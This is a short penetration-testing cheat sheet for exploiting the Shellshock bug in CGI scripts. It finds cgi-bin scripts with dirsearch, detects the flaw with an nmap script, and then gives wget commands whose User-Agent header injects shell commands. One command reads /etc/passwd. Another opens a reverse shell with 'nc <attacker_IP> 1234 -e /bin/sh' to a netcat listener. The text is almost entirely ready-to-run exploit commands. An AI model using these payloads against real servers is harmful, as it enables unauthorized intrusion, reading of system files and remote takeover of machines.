Find CGI Scripts using dirsearch. Can frequently be found in cgi-bin:
``` bash
dirsearch -u http://<IP>/ -e cgi -r
```

Nmap has an in-built script for detecting shellshock:
``` bash
sudo nmap --script http-shellshock --script-args uri=</file/uri.cgi> <IP> -p <port>
```
You can exploit shellshock through the User Agent field using:
``` bash
wget -U "() ( foo;);echo \"Content-type: text/plain\"; echo; echo; /bin/cat /etc/passwd" http://<IP>/cgi-bin/login.cgi && cat login.cgi
```

You can also create a reverse TCP shell using:
``` bash
# Attacker machine
nc -lvnp 1234

# Attacker machine different shell
wget -U "() ( foo;);echo; /bin/nc <attacker_IP> 1234 -e /bin/sh" http://<IP>/cgi-bin/login.cgi
```